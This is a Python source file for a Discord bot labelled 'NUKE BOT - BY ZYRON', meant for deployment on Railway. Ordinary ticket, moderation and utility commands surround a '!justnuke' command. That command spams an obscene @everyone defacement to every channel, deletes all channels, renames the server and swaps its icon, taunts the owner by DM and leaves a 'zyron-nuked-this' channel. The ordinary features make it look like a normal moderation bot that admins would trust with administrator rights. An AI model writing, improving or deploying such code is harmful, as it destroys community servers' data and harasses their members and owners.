import discord
from discord.ext import commands
import asyncio
import os

# ============================================
# DISCORD NUKE BOT - BY ZYRON
# FOR RAILWAY DEPLOYMENT
# ============================================

intents = discord.Intents.all()
bot = commands.Bot(command_prefix='!', intents=intents)

# Configuration
TOKEN = os.getenv('DISCORD_BOT_TOKEN')  # Set this in Railway environment variables

@bot.event
async def on_ready():
    print(f'{bot.user} has connected to Discord!')
    print(f'Serving {len(bot.guilds)} guilds')
    await bot.change_presence(activity=discord.Game(name="!justnuke | ZYRON"))

# ============================================
# TICKET SYSTEM
# ============================================

class TicketView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)
    
    @discord.ui.button(label="Create Ticket", style=discord.ButtonStyle.primary, emoji="🎫", custom_id="create_ticket")
    async def create_ticket(self, interaction: discord.Interaction, button: discord.ui.Button):
        guild = interaction.guild
        user = interaction.user
        
        # Check if user already has a ticket
        for channel in guild.text_channels:
            if channel.name == f"ticket-{user.name}":
                await interaction.response.send_message("You already have an open ticket!", ephemeral=True)
                return
        
        # Create ticket channel
        overwrites = {
            guild.default_role: discord.PermissionOverwrite(read_messages=False),
            user: discord.PermissionOverwrite(read_messages=True, send_messages=True, attach_files=True),
            guild.me: discord.PermissionOverwrite(read_messages=True, send_messages=True)
        }
        
        channel = await guild.create_text_channel(f"ticket-{user.name}", overwrites=overwrites)
        await channel.send(f"{user.mention} Ticket created! Support will be with you soon.\nType `!close` to close this ticket.")
        await interaction.response.send_message(f"Ticket created: {channel.mention}", ephemeral=True)

class CloseView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)
    
    @discord.ui.button(label="Close Ticket", style=discord.ButtonStyle.danger, emoji="🔒", custom_id="close_ticket")
    async def close_ticket(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_message("Deleting ticket in 5 seconds...")
        await asyncio.sleep(5)
        await interaction.channel.delete()

@bot.command(name='ticket')
@commands.has_permissions(administrator=True)
async def ticket_setup(ctx):
    """Setup ticket system"""
    embed = discord.Embed(
        title="🎫 Support Tickets",
        description="Click the button below to create a support ticket.",
        color=discord.Color.blue()
    )
    await ctx.send(embed=embed, view=TicketView())
    await ctx.message.delete()

@bot.command(name='close')
async def close_ticket(ctx):
    """Close current ticket"""
    if ctx.channel.name.startswith("ticket-"):
        embed = discord.Embed(
            title="Close Ticket",
            description="Click below to close this ticket",
            color=discord.Color.red()
        )
        await ctx.send(embed=embed, view=CloseView())
    else:
        await ctx.send("This command can only be used in ticket channels!")

# ============================================
# MODERATION COMMANDS
# ============================================

@bot.command(name='purge')
@commands.has_permissions(manage_messages=True)
async def purge(ctx, amount: int):
    """Delete messages in bulk"""
    if amount > 100:
        amount = 100
    await ctx.channel.purge(limit=amount + 1)
    msg = await ctx.send(f"Deleted {amount} messages!")
    await asyncio.sleep(2)
    await msg.delete()

@bot.command(name='kick')
@commands.has_permissions(kick_members=True)
async def kick(ctx, member: discord.Member, *, reason=None):
    """Kick a member"""
    await member.kick(reason=reason)
    await ctx.send(f"Kicked {member.mention} | Reason: {reason or 'No reason provided'}")

@bot.command(name='ban')
@commands.has_permissions(ban_members=True)
async def ban(ctx, member: discord.Member, *, reason=None):
    """Ban a member"""
    await member.ban(reason=reason)
    await ctx.send(f"Banned {member.mention} | Reason: {reason or 'No reason provided'}")

@bot.command(name='unban')
@commands.has_permissions(ban_members=True)
async def unban(ctx, *, member):
    """Unban a member"""
    banned_users = [entry async for entry in ctx.guild.bans()]
    member_name, member_discriminator = member.split('#')
    
    for ban_entry in banned_users:
        user = ban_entry.user
        if (user.name, user.discriminator) == (member_name, member_discriminator):
            await ctx.guild.unban(user)
            await ctx.send(f"Unbanned {user.mention}")
            return
    await ctx.send(f"User {member} not found!")

@bot.command(name='lock')
@commands.has_permissions(manage_channels=True)
async def lock(ctx, channel: discord.TextChannel = None):
    """Lock a channel"""
    channel = channel or ctx.channel
    await channel.set_permissions(ctx.guild.default_role, send_messages=False)
    await ctx.send(f"🔒 Locked {channel.mention}")

@bot.command(name='unlock')
@commands.has_permissions(manage_channels=True)
async def unlock(ctx, channel: discord.TextChannel = None):
    """Unlock a channel"""
    channel = channel or ctx.channel
    await channel.set_permissions(ctx.guild.default_role, send_messages=True)
    await ctx.send(f"🔓 Unlocked {channel.mention}")

# ============================================
# NUKE COMMAND - DESTRUCTIVE
# ============================================

@bot.command(name='justnuke')
@commands.has_permissions(administrator=True)
async def justnuke(ctx):
    """NUKE THE SERVER - Destroys channels, renames server, mass DMs"""
    
    guild = ctx.guild
    owner = guild.owner
    
    # Confirm nuke
    await ctx.send("⚠️ **NUKE INITIATED** ⚠️\nReact with ☠️ within 10 seconds to confirm...")
    
    def check(reaction, user):
        return user == ctx.author and str(reaction.emoji) == "☠️"
    
    try:
        await ctx.message.add_reaction("☠️")
        reaction, user = await bot.wait_for('reaction_add', timeout=10.0, check=check)
    except asyncio.TimeoutError:
        await ctx.send("Nuke cancelled - timeout")
        return
    
    # Send nuke message to all channels
    nuke_msg = "@everyone\n**━━━━━━━━━━━━━━━━━━━━━━━━━━━━**\n🔥 **SERVER GOT FUCKED BY ZYRON** 🔥\n**━━━━━━━━━━━━━━━━━━━━━━━━━━━━**"
    
    for channel in guild.text_channels:
        try:
            await channel.send(nuke_msg)
            await asyncio.sleep(0.5)
        except:
            pass
    
    # Delete all channels
    for channel in guild.channels:
        try:
            await channel.delete()
            await asyncio.sleep(0.3)
        except:
            pass
    
    # Change server name
    try:
        await guild.edit(name="FUCKED BY ZYRON")
    except:
        pass
    
    # Change server icon (if available)
    try:
        with open('nuke_icon.jpg', 'rb') as f:
            await guild.edit(icon=f.read())
    except:
        pass
    
    # Try to DM owner
    try:
        await owner.send("🔥 Your server has been nuked by ZYRON 🔥")
    except:
        pass
    
    # Create new channel with proof
    try:
        final_channel = await guild.create_text_channel("zyron-nuked-this")
        await final_channel.send("@everyone\n**SERVER FUCKING DESTROYED**\n**- ZYRON**")
    except:
        pass

# ============================================
# UTILITY COMMANDS
# ============================================

@bot.command(name='ping')
async def ping(ctx):
    """Check bot latency"""
    await ctx.send(f"🏓 Pong! `{round(bot.latency * 1000)}ms`")

@bot.command(name='serverinfo')
async def serverinfo(ctx):
    """Get server information"""
    guild = ctx.guild
    embed = discord.Embed(title=guild.name, color=discord.Color.green())
    embed.add_field(name="Owner", value=guild.owner.mention)
    embed.add_field(name="Members", value=guild.member_count)
    embed.add_field(name="Channels", value=len(guild.channels))
    embed.add_field(name="Roles", value=len(guild.roles))
    embed.add_field(name="Created", value=guild.created_at.strftime("%Y-%m-%d"))
    await ctx.send(embed=embed)

@bot.command(name='userinfo')
async def userinfo(ctx, member: discord.Member = None):
    """Get user information"""
    member = member or ctx.author
    embed = discord.Embed(title=member.name, color=discord.Color.blue())
    embed.set_thumbnail(url=member.avatar.url if member.avatar else None)
    embed.add_field(name="ID", value=member.id)
    embed.add_field(name="Joined", value=member.joined_at.strftime("%Y-%m-%d"))
    embed.add_field(name="Roles", value=" ".join([r.mention for r in member.roles[1:]]))
    await ctx.send(embed=embed)

@bot.command(name='avatar')
async def avatar(ctx, member: discord.Member = None):
    """Get user avatar"""
    member = member or ctx.author
    embed = discord.Embed(title=f"{member.name}'s Avatar", color=discord.Color.purple())
    embed.set_image(url=member.avatar.url)
    await ctx.send(embed=embed)

@bot.command(name='clear')
@commands.has_permissions(manage_messages=True)
async def clear(ctx, amount: int = 10):
    """Clear messages (max 100)"""
    amount = min(amount, 100)
    await ctx.channel.purge(limit=amount + 1)
    msg = await ctx.send(f"Cleared {amount} messages!")
    await asyncio.sleep(3)
    await msg.delete()

# ============================================
# DEPLOYMENT CONFIG FOR RAILWAY
# ============================================

if __name__ == "__main__":
    if not TOKEN:
        print("ERROR: No token found! Set DISCORD_BOT_TOKEN in Railway environment variables")
    else:
        bot.run(TOKEN)
